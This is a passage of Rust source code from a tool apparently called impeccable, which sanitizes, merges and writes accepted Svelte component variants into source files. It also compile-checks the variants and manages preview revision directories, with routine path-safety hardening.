                                keep = false;
                            }
                        }
                    },
                }
                i = end;
                continue;
            }
        }
        out.push(chars[i]);
        i += 1;
    }
    (keep, out)
}

fn rewrite_accepted_svelte_selector_part(
    selector: &str,
    variant_num: &str,
    param_values: Option<&Map<String, Value>>,
    root_tag: &str,
    from_scope: bool,
) -> String {
    let mut out = trim(selector).to_string();
    let has_variant = out.contains("data-impeccable-variant");
    if has_variant && !selector_has_variant(&out, variant_num) {
        return String::new();
    }
    if has_variant {
        out = strip_variant_attrs(&out, Some(variant_num)).0;
        out = strip_variant_attrs(&out, None).0;
    }
    let (keep, next) = rewrite_param_selectors(&out, param_values);
    if !keep {
        return String::new();
    }
    out = next;
    let a = SCOPE_CHILD_RE.replace_all(&out, "");
    let b = SCOPE_RE.replace_all(&a, root_tag);
    let c = WS_RUN_RE.replace_all(&b, " ");
    out = trim(&c).to_string();
    out = trim(&LEADING_COMB_RE.replace(&out, "")).to_string();
    if out.is_empty() && (has_variant || from_scope) {
        return if root_tag.is_empty() {
            ":global(*)".to_string()
        } else {
            root_tag.to_string()
        };
    }
    out
}

fn rewrite_accepted_svelte_selector(
    prelude: &str,
    variant_num: &str,
    param_values: Option<&Map<String, Value>>,
    root_tag: &str,
    from_scope: bool,
) -> String {
    let mut rewritten = Vec::new();
    for selector in split_selector_list(prelude) {
        let next = rewrite_accepted_svelte_selector_part(
            &selector,
            variant_num,
            param_values,
            root_tag,
            from_scope,
        );
        if !next.is_empty() {
            rewritten.push(next);
        }
    }
    rewritten.join(", ")
}

fn format_css_rule(selector: &str, body: &str) -> String {
    format!("{} {{ {} }}", selector, trim(body))
}

fn append_sanitized_css_rule(
    output: &mut Vec<String>,
    rule: &RawRule,
    variant_num: &str,
    param_values: Option<&Map<String, Value>>,
    root_tag: &str,
) {
    let prelude = trim(&rule.prelude);
    let body = trim(&rule.body);
    if prelude.is_empty() || body.is_empty() || READY_DECL_RE.is_match(body) {
        return;
    }
    if SCOPE_PRELUDE_RE.is_match(prelude) {
        if prelude.contains("data-impeccable-variant")
            && !selector_has_variant(prelude, variant_num)
        {
            return;
        }
        for inner in parse_css_rules(body) {
            let rewritten = rewrite_accepted_svelte_selector(
                &inner.prelude,
                variant_num,
                param_values,
                root_tag,
                true,
            );
            if rewritten.is_empty() || READY_DECL_RE.is_match(&inner.body) {
                continue;
            }
            output.push(format_css_rule(&rewritten, &inner.body));
        }
        return;
    }
    let rewritten =
        rewrite_accepted_svelte_selector(prelude, variant_num, param_values, root_tag, false);
    if rewritten.is_empty() {
        return;
    }
    output.push(format_css_rule(&rewritten, body));
}

/// JS: sanitizeAcceptedSvelteCss(cssLines, variantNum, paramValues, rootTag)
pub(crate) fn sanitize_accepted_component_css(
    css_lines: &[String],
    variant_num: &str,
    param_values: Option<&Map<String, Value>>,
    root_tag: &str,
) -> Vec<String> {
    let css = css_lines.join("\n");
    if !css.contains("data-impeccable-variant") && !css.contains("impeccable-variant-ready") {
        return css_lines.to_vec();
    }
    let mut output: Vec<String> = Vec::new();
    for rule in parse_css_rules(&css) {
        append_sanitized_css_rule(&mut output, &rule, variant_num, param_values, root_tag);
    }
    output
        .join("\n")
        .split('\n')
        .map(|l| trim_end_js(l).to_string())
        .filter(|l| !trim(l).is_empty())
        .collect()
}

// ---------------------------------------------------------------------------
// Accept
// ---------------------------------------------------------------------------

struct OpeningTag {
    raw: String,
    prefix: String,
    tag: String,
    attrs: String,
    close: String,
}

static OPENING_TAG_RE: Lazy<Regex> = Lazy::new(|| {
    Regex::new(&format!(
        r"(?s)^({ws}*<)([A-Za-z][A-Za-z0-9_:-]*)([^>]*?)(/?>)",
        ws = WS
    ))
    .unwrap()
});

/// JS: matchOpeningTag(markup)
fn match_opening_tag(markup: &str) -> Option<OpeningTag> {
    let c = OPENING_TAG_RE.captures(markup)?;
    Some(OpeningTag {
        raw: c[0].to_string(),
        prefix: c[1].to_string(),
        tag: c[2].to_string(),
        attrs: c.get(3).map(|m| m.as_str()).unwrap_or("").to_string(),
        close: c[4].to_string(),
    })
}

struct AttrSeg {
    name: String,
    raw: String,
    start: usize,
    end: usize,
}

static ATTR_SEG_RE: Lazy<Regex> = Lazy::new(|| {
    Regex::new(&format!(
        r#"([A-Za-z_:][A-Za-z0-9_:.-]*)(?:{ws}*={ws}*(?:"[^"]*"|'[^']*'|\{{[^}}]*\}}|[^{wsc}"'>=]+))?"#,
        ws = WS,
        wsc = &WS[1..WS.len() - 1]
    ))
    .unwrap()
});

/// JS: parseAttrSegments(attrs) → insertion-ordered map name → segment
/// (later duplicates replace the value but keep the first position).
fn parse_attr_segments(attrs: &str) -> Vec<AttrSeg> {
    let mut out: Vec<AttrSeg> = Vec::new();
    for c in ATTR_SEG_RE.captures_iter(attrs) {
        let whole = c.get(0).unwrap();
        let seg = AttrSeg {
            name: c[1].to_string(),
            raw: whole.as_str().to_string(),
            start: whole.start(),
            end: whole.end(),
        };
        if let Some(existing) = out.iter_mut().find(|s| s.name == seg.name) {
            *existing = seg;
        } else {
            out.push(seg);
        }
    }
    out
}

fn class_value_of(raw: &str) -> Option<(char, String)> {
    let chars: Vec<char> = raw.chars().collect();
    let needle: Vec<char> = "class".chars().collect();
    let mut i = 0;
    while i + needle.len() <= chars.len() {
        if chars[i..i + needle.len()] == needle[..] {
            let mut j = i + needle.len();
            while j < chars.len() && impeccable_core::js::is_js_whitespace(chars[j]) {
                j += 1;
            }
            if j < chars.len() && chars[j] == '=' {
                j += 1;
                while j < chars.len() && impeccable_core::js::is_js_whitespace(chars[j]) {
                    j += 1;
                }
                if let Some((content, _)) = quoted_lazy(&chars, j, &|_, _| true) {
                    return Some((chars[j], content));
                }
            }
        }
        i += 1;
    }
    None
}

/// JS: mergeStaticClassAttr(originalClass, variantClass)
fn merge_static_class_attr(original_raw: &str, variant_raw: &str) -> Option<String> {
    let (_, ov) = class_value_of(original_raw)?;
    let (q, vv) = class_value_of(variant_raw)?;
    let mut classes: Vec<String> = Vec::new();
    for c in split_ws(&vv).into_iter().chain(split_ws(&ov)) {
        if !classes.contains(&c) {
            classes.push(c);
        }
    }
    Some(format!("class={}{}{}", q, classes.join(" "), q))
}

/// JS: mergeOriginalTopLevelAttrs(markup, originalMarkup)
fn merge_original_top_level_attrs(markup: &str, original_markup: &str) -> String {
    let (Some(variant_open), Some(original_open)) = (
        match_opening_tag(markup),
        match_opening_tag(original_markup),
    ) else {
        return markup.to_string();
    };
    if variant_open.tag.to_lowercase() != original_open.tag.to_lowercase() {
        return markup.to_string();
    }
    let variant_attrs = parse_attr_segments(&variant_open.attrs);
    let original_attrs = parse_attr_segments(&original_open.attrs);
    let mut additions: Vec<String> = Vec::new();
    let mut attrs = variant_open.attrs.clone();

    let original_class = original_attrs.iter().find(|a| a.name == "class");
    let variant_class = variant_attrs.iter().find(|a| a.name == "class");
    match (original_class, variant_class) {
        (Some(oc), Some(vc)) => {
            if let Some(merged) = merge_static_class_attr(&oc.raw, &vc.raw) {
                attrs = format!(
                    "{}{}{}",
                    &variant_open.attrs[..vc.start],
                    merged,
                    &variant_open.attrs[vc.end..]
                );
            }
        }
        (Some(oc), None) => additions.push(oc.raw.clone()),
        _ => {}
    }
    for attr in &original_attrs {
        if attr.name == "class" {
            continue;
        }
        if !variant_attrs.iter().any(|v| v.name == attr.name) {
            additions.push(attr.raw.clone());
        }
    }
    if additions.is_empty() && attrs == variant_open.attrs {
        return markup.to_string();
    }
    let next_open = format!(
        "{}{}{}{}{}",
        variant_open.prefix,
        variant_open.tag,
        attrs,
        additions
            .iter()
            .map(|a| format!(" {}", trim(a)))
            .collect::<String>(),
        variant_open.close
    );
    format!("{}{}", next_open, &markup[variant_open.raw.len()..])
}

/// JS: reindentPreservingStructure(lines, indent)
pub fn reindent_preserving_structure(lines: &[String], indent: &str) -> Vec<String> {
    let non_empty: Vec<&String> = lines.iter().filter(|l| !trim(l).is_empty()).collect();
    if non_empty.is_empty() {
        return lines.iter().map(|_| String::new()).collect();
    }
    let min_indent = non_empty
        .iter()
        .map(|l| leading_ws(l).chars().count())
        .min()
        .unwrap_or(0);
    lines
        .iter()
        .map(|line| {
            if trim(line).is_empty() {
                return String::new();
            }
            let current = leading_ws(line).chars().count();
            format!(
                "{}{}",
                indent,
                crate::wrap_common::slice_chars(line, min_indent.min(current))
            )
        })
        .collect()
}

fn style_block_text(source: &str) -> String {
    STYLE_CAP_RE
        .captures(source)
        .map(|c| c[1].to_string())
        .unwrap_or_default()
}

/// The last `<style ...>...</style>` match: (start, end, open tag, inner).
fn last_style_block(text: &str) -> Option<(usize, usize, String, String)> {
    let mut last = None;
    for c in STYLE_CAP_RE.captures_iter(text) {
        let whole = c.get(0).unwrap();
        let open_end = whole.as_str().find('>').map(|i| i + 1).unwrap_or(0);
        last = Some((
            whole.start(),
            whole.end(),
            whole.as_str()[..open_end].to_string(),
            c[1].to_string(),
        ));
    }
    last
}

fn indent_css_block(css: &str) -> String {
    css.split('\n')
        .map(|l| {
            if trim(l).is_empty() {
                String::new()
            } else {
                format!("  {}", l)
            }
        })
        .collect::<Vec<_>>()
        .join("\n")
}

/// JS: removeSelectorsFromSvelteSource(sourceText, selectors) → (text, removed)
pub fn remove_selectors_from_svelte_source(
    source: &str,
    selectors: &[String],
) -> (String, Vec<String>) {
    let Some((start, end, open_tag, inner)) = last_style_block(source) else {
        return (source.to_string(), Vec::new());
    };
    let mut removed: Vec<String> = Vec::new();
    fn transform(
        nodes: &[CssNode],
        selectors: &[String],
        removed: &mut Vec<String>,
    ) -> Vec<CssNode> {
        let mut kept = Vec::new();
        for node in nodes {
            match node {
                CssNode::Rule { prelude, body } => {
                    let mut survivors: Vec<String> = Vec::new();
                    for selector in split_selector_list(prelude) {
                        let n = normalize_selector(&selector);
                        if selectors.contains(&n) {
                            removed.push(n);
                        } else {
                            survivors.push(selector);
                        }
                    }
                    if !survivors.is_empty() {
                        kept.push(CssNode::Rule {
                            prelude: survivors.join(", "),
                            body: body.clone(),
                        });
                    }
                }
                CssNode::At {
                    children: Some(children),
                    name,
                    prelude,
                    statement,
                    ..
                } => {
                    let kids = transform(children, selectors, removed);
                    if !kids.is_empty() {
                        kept.push(CssNode::At {
                            name: name.clone(),
                            prelude: prelude.clone(),
                            children: Some(kids),
                            body: None,
                            statement: *statement,
                        });
                    }
                }
                other => kept.push(other.clone()),
            }
        }
        kept
    }
    let nodes = transform(&parse_stylesheet(&inner), selectors, &mut removed);
    if removed.is_empty() {
        return (source.to_string(), removed);
    }
    let rebuilt = format!(
        "{}\n{}\n</style>",
        open_tag,
        indent_css_block(&serialize_nodes(&nodes, ""))
    );
    (
        format!("{}{}{}", &source[..start], rebuilt, &source[end..]),
        removed,
    )
}

/// JS: findLostSelectors(beforeSource, afterSource, prunedSelectors)
pub fn find_lost_selectors(before: &str, after: &str, pruned: &[String]) -> Vec<String> {
    let before_sel = collect_all_selectors(&style_block_text(before));
    let after_sel = collect_all_selectors(&style_block_text(after));
    let pruned: BTreeSet<String> = pruned.iter().map(|s| normalize_selector(s)).collect();
    before_sel
        .into_iter()
        .filter(|s| !after_sel.contains(s) && !pruned.contains(s))
        .collect()
}

fn read_declared_params(manifest: &Map<String, Value>, variant_num: &str) -> Vec<Value> {
    let Some(dir) = session_dir_of(manifest) else {
        return Vec::new();
    };
    let path = jsp::join(&[&dir, "params.json"]);
    let Some(text) = read_session_file(&path) else {
        return Vec::new();
    };
    let Ok(raw) = serde_json::from_str::<Value>(&text) else {
        return Vec::new();
    };
    match raw.get(variant_num) {
        Some(Value::Array(a)) => a.clone(),
        _ => Vec::new(),
    }
}

/// JS: mergeCssIntoSvelteSource(sourceText, incomingCss) → (text, replaced, appended)
pub fn merge_css_into_svelte_source(source: &str, incoming: &str) -> (String, i64, i64) {
    match last_style_block(source) {
        None => {
            let (css, replaced, appended) = reconcile_css("", incoming);
            let base = source.trim_end_matches(impeccable_core::js::is_js_whitespace);
            (
                format!(
                    "{}\n\n<style>\n{}\n</style>\n",
                    base,
                    indent_css_block(&css)
                ),
                replaced,
                appended,
            )
        }
        Some((start, end, open_tag, inner)) => {
            let (css, replaced, appended) = reconcile_css(&inner, incoming);
            let block = format!("{}\n{}\n</style>", open_tag, indent_css_block(&css));
            (
                format!("{}{}{}", &source[..start], block, &source[end..]),
                replaced,
                appended,
            )
        }
    }
}

static SCRIPT_ANY_RE: Lazy<Regex> = Lazy::new(|| Regex::new(r"(?is)<script.*?</script>").unwrap());
static STYLE_ANY_RE: Lazy<Regex> = Lazy::new(|| Regex::new(r"(?is)<style.*?</style>").unwrap());
static COMMENT_RE: Lazy<Regex> = Lazy::new(|| Regex::new(r"(?s)<!--.*?-->").unwrap());
static ANY_TAG_RE: Lazy<Regex> = Lazy::new(|| Regex::new(r"<[^>]+>").unwrap());
static VISIBLE_TAG_RE: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r"(?i)<(img|svg|canvas|video|audio|picture|input|button|select|textarea)(?-u:\b)")
        .unwrap()
});
static DATA_IMPECCABLE_ATTR_RE: Lazy<Regex> =
    Lazy::new(|| Regex::new(&format!(r"(?-u:\b)data-impeccable-[A-Za-z0-9_-]*{}*=", WS)).unwrap());

fn svelte_markup_has_visible_content(markup: &str) -> bool {
    let a = SCRIPT_ANY_RE.replace_all(markup, "");
    let b = STYLE_ANY_RE.replace_all(&a, "");
    let c = COMMENT_RE.replace_all(&b, "");
    let d = ANY_TAG_RE.replace_all(&c, " ");
    let e = WS_RUN_RE.replace_all(&d, " ");
    if !trim(&e).is_empty() {
        return true;
    }
    VISIBLE_TAG_RE.is_match(markup)
}

/// The base result fields for the component accept path.
fn result_base(manifest: &Map<String, Value>) -> Vec<(&'static str, Value)> {
    let sf = manifest.get("sourceFile").cloned().unwrap_or(Value::Null);
    vec![
        ("file", sf.clone()),
        ("sourceFile", sf),
        ("previewMode", Value::String("svelte-component".into())),
        (
            "componentDir",
            manifest.get("componentDir").cloned().unwrap_or(Value::Null),
        ),
        ("carbonize", Value::Bool(false)),
    ]
}

fn with_base(mut head: Map<String, Value>, manifest: &Map<String, Value>) -> Value {
    for (k, v) in result_base(manifest) {
        head.insert(k.to_string(), v);
    }
    Value::Object(head)
}

fn failure(error: String, manifest: &Map<String, Value>) -> Value {
    let mut m = Map::new();
    m.insert("handled".into(), Value::Bool(false));
    m.insert("error".into(), Value::String(error));
    with_base(m, manifest)
}

fn js_integer(v: Option<&Value>) -> Option<i64> {
    let n = crate::util::js_number(v)?;
    if n.is_finite() && n.fract() == 0.0 {
        Some(n as i64)
    } else {
        None
    }
}

/// JS: inlineSvelteComponentAccept(manifest, variantNum, paramValues, cwd).
/// `Err(message)` is a thrown error (resolveSourceFile).
pub fn inline_svelte_component_accept(
    manifest: &Map<String, Value>,
    variant_num: &str,
    param_values: Option<&Map<String, Value>>,
    cwd: &str,
) -> Result<Value, String> {
    let source_file =
        resolve_source_file(manifest.get("sourceFile").and_then(|v| v.as_str()), cwd)?;
    let Some(session_dir) = session_dir_of(manifest) else {
        return Ok(failure(
            format!("Variant {} not found", variant_num),
            manifest,
        ));
    };
    let variant_path = jsp::join(&[&session_dir, &format!("v{}.svelte", variant_num)]);
    let Some(variant_text) = read_session_file(&variant_path) else {
        return Ok(failure(
            format!("Variant {} not found", variant_num),
            manifest,
        ));
    };
    let (markup, css_lines) = parse_svelte_component_file(&variant_text);
    if manifest.get("mode").and_then(|v| v.as_str()) == Some("insert") {
        return Ok(inline_svelte_component_insert_accept(
            manifest,
            &markup,
            &css_lines,
            variant_num,
            param_values,
            &source_file,
            cwd,
        ));
    }

    let root_tag = match_opening_tag(&markup)
        .map(|t| t.tag)
        .unwrap_or_else(|| "div".to_string());
    let contract: Vec<Value> = match manifest.get("propContract") {
        Some(Value::Array(a)) => a.clone(),
        _ => Vec::new(),
    };
    let compiler: Option<SharedBridge> = load_svelte_compiler(cwd);
    let original_markup = manifest
        .get("originalMarkup")
        .and_then(|v| v.as_str())
        .unwrap_or("");
    let merged_markup = merge_original_top_level_attrs(&markup, original_markup);

    let contract_version = crate::util::js_number(manifest.get("contractVersion"));
    let restored_text = if contract_version == Some(2.0) && compiler.is_some() {
        let bridge = compiler.clone().unwrap();
        let restored = {
            let mut guard = bridge.lock().unwrap();
            let mut parse = |src: &str| guard.parse(src);
            restore_svelte_markup(&merged_markup, &contract, &mut parse)
        };
        match restored {
            Ok(m) => m,
            Err(reason) => {
                return Ok(failure(
                    format!("Accepted variant does not parse: {}", reason),
                    manifest,
                ));
            }
        }
    } else {
        substitute_props_with_exprs(&merged_markup, &contract)
    };
    let restored_markup: Vec<String> = restored_text
        .split('\n')
        .map(|l| trim_end_js(l).to_string())
        .collect();

    let source_content = safe_read(&source_file).unwrap_or_default();
    let source_lines: Vec<String> = source_content.split('\n').map(String::from).collect();
    let start = js_integer(manifest.get("sourceStartLine")).map(|n| n - 1);
    let end = js_integer(manifest.get("sourceEndLine")).map(|n| n - 1);
    let (Some(start), Some(end)) = (start, end) else {
        return Ok(failure(
            format!(
                "Invalid source line range for {}",
                manifest
                    .get("sourceFile")
                    .and_then(|v| v.as_str())
                    .unwrap_or("undefined")
            ),
            manifest,
        ));
    };
    if start < 0 || end < start || end as usize >= source_lines.len() {
        return Ok(failure(
            format!(
                "Invalid source line range for {}",
                manifest
                    .get("sourceFile")
                    .and_then(|v| v.as_str())
                    .unwrap_or("undefined")
            ),
            manifest,
        ));
    }
    let start = start as usize;
    let end = end as usize;

    let indent = leading_ws(&source_lines[start]);
    let indented_markup = reindent_preserving_structure(&restored_markup, &indent);
    let mut new_lines: Vec<String> = Vec::new();
    new_lines.extend_from_slice(&source_lines[..start]);
    new_lines.extend(indented_markup);
    new_lines.extend_from_slice(&source_lines[end + 1..]);

    let compile_fn = |bridge: &SharedBridge| {
        let b = bridge.clone();
        move |src: &str| -> Option<Vec<crate::accept_css::UnusedWarning>> {
            let mut guard = b.lock().unwrap();
            guard.compile(src).ok()
        }
    };

    let pre_unused: BTreeSet<String> = match &compiler {
        Some(bridge) => {
            let f = compile_fn(bridge);
            collect_unused_selectors(&source_content, &f)
        }
        None => BTreeSet::new(),
    };

    let declared_params = read_declared_params(manifest, variant_num);
    let mut variant_css = css_lines.join("\n");
    if variant_css.contains("data-impeccable-variant")
        || variant_css.contains("impeccable-variant-ready")
    {
        variant_css =
            sanitize_accepted_component_css(&css_lines, variant_num, param_values, &root_tag)
                .join("\n");
    }
    let empty = Map::new();
    let baked_css = bake_param_values(
        &variant_css,
        &declared_params,
        param_values.unwrap_or(&empty),
    );
    let mut css_replaced = 0i64;
    let mut css_appended = 0i64;
    let mut css_pruned: Vec<String> = Vec::new();
    let mut css_superseded: Vec<String> = Vec::new();
    if !trim(&baked_css).is_empty() {
        let (text, replaced, appended) =
            merge_css_into_svelte_source(&new_lines.join("\n"), &baked_css);
        new_lines = text.split('\n').map(String::from).collect();
        css_replaced = replaced;
        css_appended = appended;
    }
    let mut final_text = new_lines.join("\n");

    // Preview truth: seeded selectors the variant did not re-declare.
    let mut outside: Vec<String> = Vec::new();
    outside.extend_from_slice(&source_lines[..start]);
    outside.extend_from_slice(&source_lines[end + 1..]);
    let outside_markup = STYLE_RE.replace_all(&outside.join("\n"), "").into_owned();
    let mut outside_classes: BTreeSet<String> = BTreeSet::new();
    for value in class_attr_values(&outside_markup) {
        for cls in split_ws(&value) {
            if !cls.contains('{') {
                outside_classes.insert(cls);
            }
        }
    }
    static DIRECTIVE_RE: Lazy<Regex> = Lazy::new(|| Regex::new(r"class:([A-Za-z0-9_-]+)").unwrap());
    for c in DIRECTIVE_RE.captures_iter(&outside_markup) {
        outside_classes.insert(c[1].to_string());
    }
    static CLASS_TOKEN_RE: Lazy<Regex> = Lazy::new(|| Regex::new(r"\.([A-Za-z0-9_-]+)").unwrap());
    let used_outside = |selector: &str| -> bool {
        CLASS_TOKEN_RE
            .captures_iter(selector)
            .any(|c| outside_classes.contains(&c[1]))
    };
    let incoming_selectors = collect_all_selectors(&baked_css);
    let superseded: Vec<String> = match manifest.get("seededSelectors") {
        Some(Value::Array(a)) => a
            .iter()
            .map(|v| normalize_selector(&crate::accept_css::js_string(v)))
            .filter(|s| !s.is_empty() && !incoming_selectors.contains(s) && !used_outside(s))
            .collect(),
        _ => Vec::new(),
    };
    if !superseded.is_empty() {
        let (text, removed) = remove_selectors_from_svelte_source(&final_text, &superseded);
        final_text = text;
        css_superseded = removed;
    }

    if let Some(bridge) = &compiler {
        let f = compile_fn(bridge);
        let (src, removed) = prune_unused_selectors(&final_text, &f, &pre_unused);
        final_text = src;
        css_pruned = removed;
    }

    let mut all_removed: Vec<String> = css_pruned.clone();
    all_removed.extend(css_superseded.iter().cloned());
    let lost = find_lost_selectors(&source_content, &final_text, &all_removed);
    if !lost.is_empty() {
        let mut m = Map::new();
        m.insert("handled".into(), Value::Bool(false));
        m.insert(
            "error".into(),
            Value::String(format!(
                "CSS reconciliation would lose selectors from the existing style block: {}. Source not modified; accept the variant manually.",
                lost.join(", ")
            )),
        );
        m.insert("mode".into(), Value::String("error".into()));
        return Ok(with_base(m, manifest));
    }

    if let Err(e) = std::fs::write(&source_file, &final_text) {
        return Ok(failure(
            format!("Failed to write Svelte source: {}", e),
            manifest,
        ));
    }
    remove_svelte_component_session(
        manifest.get("id").and_then(|v| v.as_str()).unwrap_or(""),
        cwd,
    );

    let (clean, findings) = verify_accepted_source(&final_text);
    let mut m = Map::new();
    m.insert("handled".into(), Value::Bool(true));
    m.insert(
        "css".into(),
        json!({ "replaced": css_replaced, "appended": css_appended, "pruned": css_pruned, "superseded": css_superseded }),
    );
    m.insert(
        "verify".into(),
        json!({ "clean": clean, "findings": findings }),
    );
    Ok(with_base(m, manifest))
}

/// JS: substitutePropsWithExprs(markup, contract)
fn substitute_props_with_exprs(markup: &str, contract: &[Value]) -> String {
    let mut out = markup.to_string();
    for entry in contract {
        let prop = entry
            .get("prop")
            .and_then(|v| v.as_str())
            .unwrap_or("undefined");
        let expr = entry
            .get("expr")
            .and_then(|v| v.as_str())
            .unwrap_or("undefined");
        out = out.replace(&format!("{{{}}}", prop), &format!("{{{}}}", expr));
    }
    out
}

fn inline_svelte_component_insert_accept(
    manifest: &Map<String, Value>,
    markup: &str,
    css_lines: &[String],
    variant_num: &str,
    param_values: Option<&Map<String, Value>>,
    source_file: &str,
    cwd: &str,
) -> Value {
    if !svelte_markup_has_visible_content(markup) {
        return failure(
            "Accepted Svelte insert variant is empty".to_string(),
            manifest,
        );
    }
    if DATA_IMPECCABLE_ATTR_RE.is_match(markup) {
        return failure(
            "Accepted Svelte insert variant contains preview-only data-impeccable attributes"
                .to_string(),
            manifest,
        );
    }
    let root_tag = match_opening_tag(markup)
        .map(|t| t.tag)
        .unwrap_or_else(|| "div".to_string());
    let restored_markup: Vec<String> = markup
        .split('\n')
        .map(|l| trim_end_js(l).to_string())
        .collect();
    let source_content = safe_read(source_file).unwrap_or_default();
    let source_lines: Vec<String> = source_content.split('\n').map(String::from).collect();
    let insert_index = js_integer(manifest.get("insertLine")).map(|n| n - 1);
    let Some(insert_index) =
        insert_index.filter(|i| *i >= 0 && (*i as usize) <= source_lines.len())
    else {
        return failure(
            format!(
                "Invalid insert line for {}",
                manifest
                    .get("sourceFile")
                    .and_then(|v| v.as_str())
                    .unwrap_or("undefined")
            ),
            manifest,
        );
    };
    let insert_index = insert_index as usize;
    let nearby = source_lines
        .get(insert_index)
        .or_else(|| {
            if insert_index > 0 {
                source_lines.get(insert_index - 1)
            } else {
                None
            }
        })
        .cloned()
        .unwrap_or_default();
    let indent = leading_ws(&nearby);
    let indented = reindent_preserving_structure(&restored_markup, &indent);
    let mut new_lines: Vec<String> = Vec::new();
    new_lines.extend_from_slice(&source_lines[..insert_index]);
    new_lines.extend(indented);
    new_lines.extend_from_slice(&source_lines[insert_index..]);

    let mut variant_css = css_lines.join("\n");
    if variant_css.contains("data-impeccable-variant")
        || variant_css.contains("impeccable-variant-ready")
    {
        variant_css =
            sanitize_accepted_component_css(css_lines, variant_num, param_values, &root_tag)
                .join("\n");
    }
    let declared = read_declared_params(manifest, variant_num);
    let empty = Map::new();
    let baked = bake_param_values(&variant_css, &declared, param_values.unwrap_or(&empty));
    if !trim(&baked).is_empty() {
        let (text, _, _) = merge_css_into_svelte_source(&new_lines.join("\n"), &baked);
        new_lines = text.split('\n').map(String::from).collect();
    }
    let final_text = new_lines.join("\n");
    if let Err(e) = std::fs::write(source_file, &final_text) {
        return failure(format!("Failed to write Svelte source: {}", e), manifest);
    }
    remove_svelte_component_session(
        manifest.get("id").and_then(|v| v.as_str()).unwrap_or(""),
        cwd,
    );
    let (clean, findings) = verify_accepted_source(&final_text);
    let mut m = Map::new();
    m.insert("handled".into(), Value::Bool(true));
    m.insert(
        "verify".into(),
        json!({ "clean": clean, "findings": findings }),
    );
    with_base(m, manifest)
}

/// JS: removeSvelteComponentSession(id, cwd)
pub fn remove_svelte_component_session(id: &str, cwd: &str) {
    // impeccable#46: callers pass the manifest's own id. An unsafe one removes nothing.
    if safe_session_id(id).is_err() || !session_root_inside(cwd, SVELTE_COMPONENT_ROOT) {
        return;
    }
    let dir = component_session_dir(id, cwd);
    let _ = std::fs::remove_dir_all(&dir);
}

/// JS: compileCheckVariants(id, cwd) → { ok, failures, checked }
pub fn compile_check_variants(id: &str, cwd: &str) -> Value {
    let empty = json!({ "ok": true, "failures": [], "checked": 0 });
    let Ok(Some(manifest)) = find_svelte_component_manifest(id, cwd) else {
        return empty;
    };
    if manifest.get("previewMode").and_then(Value::as_str) == Some("vue-component") {
        let dir = component_session_dir(id, cwd);
        let count = manifest.get("count").and_then(Value::as_u64).unwrap_or(0);
        let mut failures = Vec::new();
        for n in 1..=count {
            let file = jsp::join(&[&dir, &format!("v{n}.vue")]);
            let result = safe_read(&file)
                .ok_or_else(|| "Variant file is missing".to_string())
                .and_then(|source| crate::vue_component::analyze(&source, &file, cwd));
            if let Err(message) = result {
                failures.push(json!({"file":file,"message":message}));
            }
        }
        return json!({"ok":failures.is_empty(),"failures":failures,"checked":count});
    }
    let Some(manifest_path) = manifest.get("manifestPath").and_then(|v| v.as_str()) else {
        return empty;
    };
    let Some(bridge) = load_svelte_compiler(cwd) else {
        return empty;
    };
    let session_dir = jsp::dirname(manifest_path);
    let Some(entries) = crate::source_search::read_dir_sorted(&session_dir) else {
        return empty;
    };
    static VARIANT_FILE_RE: Lazy<Regex> = Lazy::new(|| Regex::new(r"^v\d+\.svelte$").unwrap());
    // impeccable#87 r1: the path the agent is told to fix is the directory checked here, not the committed
    // manifest's `componentDir`, and a variant is read only as a regular file.
    let component_dir = fwd(&jsp::relative("/", cwd, &session_dir));
    let mut failures = Vec::new();
    let mut checked = 0;
    for entry in entries {
        if !VARIANT_FILE_RE.is_match(&entry.name) || !entry.is_file {
            continue;
        }
        checked += 1;
        let source =
            read_session_file(&jsp::join(&[&session_dir, &entry.name])).unwrap_or_default();
        let result = bridge.lock().unwrap().compile(&source);
        if let Err(err) = result {
            let first_line = err.message.split('\n').next().unwrap_or("");
            let message: String = first_line
                .encode_utf16()
                .take(300)
                .collect::<Vec<u16>>()
                .pipe_from_utf16();
            failures.push(json!({
                "file": format!("{}/{}", component_dir, entry.name),
                "line": err.line,
                "column": err.column,
                "message": message,
            }));
        }
    }
    json!({ "ok": failures.is_empty(), "failures": failures, "checked": checked })
}

trait PipeU16 {
    fn pipe_from_utf16(self) -> String;
}
impl PipeU16 for Vec<u16> {
    fn pipe_from_utf16(self) -> String {
        String::from_utf16_lossy(&self)
    }
}

/// JS: bumpSvelteComponentPreviewRevision(id, cwd) → { revision, revisionDir } or None
pub fn bump_svelte_component_preview_revision(id: &str, cwd: &str) -> Option<Value> {
    let manifest = find_svelte_component_manifest(id, cwd).ok()??;
    let manifest_path = manifest
        .get("manifestPath")
        .and_then(|v| v.as_str())?
        .to_string();
    let session_dir = jsp::dirname(&manifest_path);
    // impeccable#87 r1: a committed `"revision": 9.3e18` saturates to `i64::MAX`; `+ 1` panicked in a debug build.
    let revision =
        (crate::util::js_number(manifest.get("revision")).unwrap_or(0.0) as i64).saturating_add(1);
    let rev_dir_name = format!("r{}", revision);
    let rev_dir = jsp::join(&[&session_dir, &rev_dir_name]);
    // impeccable#87: a fresh directory, so no copy lands through a committed `r2 -> ~` or a link inside one.
    // `remove_dir_all` removes a link itself, not its target; a committed regular file `r2` is removed too (r1),
    // or `create_dir` failed on it at every bump.
    if std::fs::remove_dir_all(&rev_dir).is_err() {
        let _ = std::fs::remove_file(&rev_dir);
    }
    std::fs::create_dir(&rev_dir).ok()?;
    let entries = crate::source_search::read_dir_sorted(&session_dir).unwrap_or_default();
    for entry in &entries {
        if !entry.is_file || entry.name == "manifest.json" {
            continue;
        }
        std::fs::copy(
            jsp::join(&[&session_dir, &entry.name]),
            jsp::join(&[&rev_dir, &entry.name]),
        )
        .ok()?;
    }
    static REV_RE: Lazy<Regex> = Lazy::new(|| Regex::new(r"^r\d+$").unwrap());
    for entry in &entries {
        if entry.is_dir && REV_RE.is_match(&entry.name) && entry.name != rev_dir_name {
            let _ = std::fs::remove_dir_all(jsp::join(&[&session_dir, &entry.name]));
        }
    }
    let rel_session_dir = fwd(&jsp::relative("/", cwd, &session_dir));
    let mut updated = manifest.clone();
    updated.shift_remove("manifestPath");
    updated.insert("revision".into(), json!(revision));
    updated.insert(
        "revisionDir".into(),
        Value::String(format!("{}/{}", rel_session_dir, rev_dir_name)),
    );
    updated.insert("revisionDirAbs".into(), Value::String(fwd(&rev_dir)));
    write_no_follow(
        &manifest_path,
        &format!("{}\n", json_pretty(&Value::Object(updated.clone()))),
    )
    .ok()?;
    Some(json!({ "revision": revision, "revisionDir": updated.get("revisionDir") }))
}

